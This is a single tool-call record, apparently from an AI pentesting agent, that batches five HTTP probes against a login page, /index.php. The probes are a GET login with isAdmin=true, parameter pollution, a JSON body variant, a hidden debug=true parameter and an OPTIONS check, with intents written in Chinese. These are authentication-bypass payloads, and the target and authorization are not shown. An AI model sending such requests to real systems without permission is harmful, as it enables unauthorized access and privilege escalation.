# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"method_param_bypass_batch","next_movements":[{"id":"http_method_param_bypass","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"test_get_method\",\"tool_name\":\"do_http_request\",\"call_intent\":\"item1: GET /index.php?username=admin\u0026password=x\u0026isAdmin=true 检查GET方式登录\",\"depends_on\":[]},{\"call_id\":\"test_param_pollution\",\"tool_name\":\"do_http_request\",\"call_intent\":\"item2: POST username=admin\u0026username=test\u0026password=x\u0026isAdmin=true 参数污染检测\",\"depends_on\":[]},{\"call_id\":\"test_json_contenttype\",\"tool_name\":\"do_http_request\",\"call_intent\":\"item3: POST application/json {username:admin,password:x,isAdmin:true} 检查JSON支持\",\"depends_on\":[]},{\"call_id\":\"test_url_param_inject\",\"tool_name\":\"do_http_request\",\"call_intent\":\"item4: POST /index.php?debug=true 附加URL隐藏参数\",\"depends_on\":[]},{\"call_id\":\"test_options_method\",\"tool_name\":\"do_http_request\",\"call_intent\":\"item5: OPTIONS /index.php 检查Allow头\",\"depends_on\":[]}]"}
```

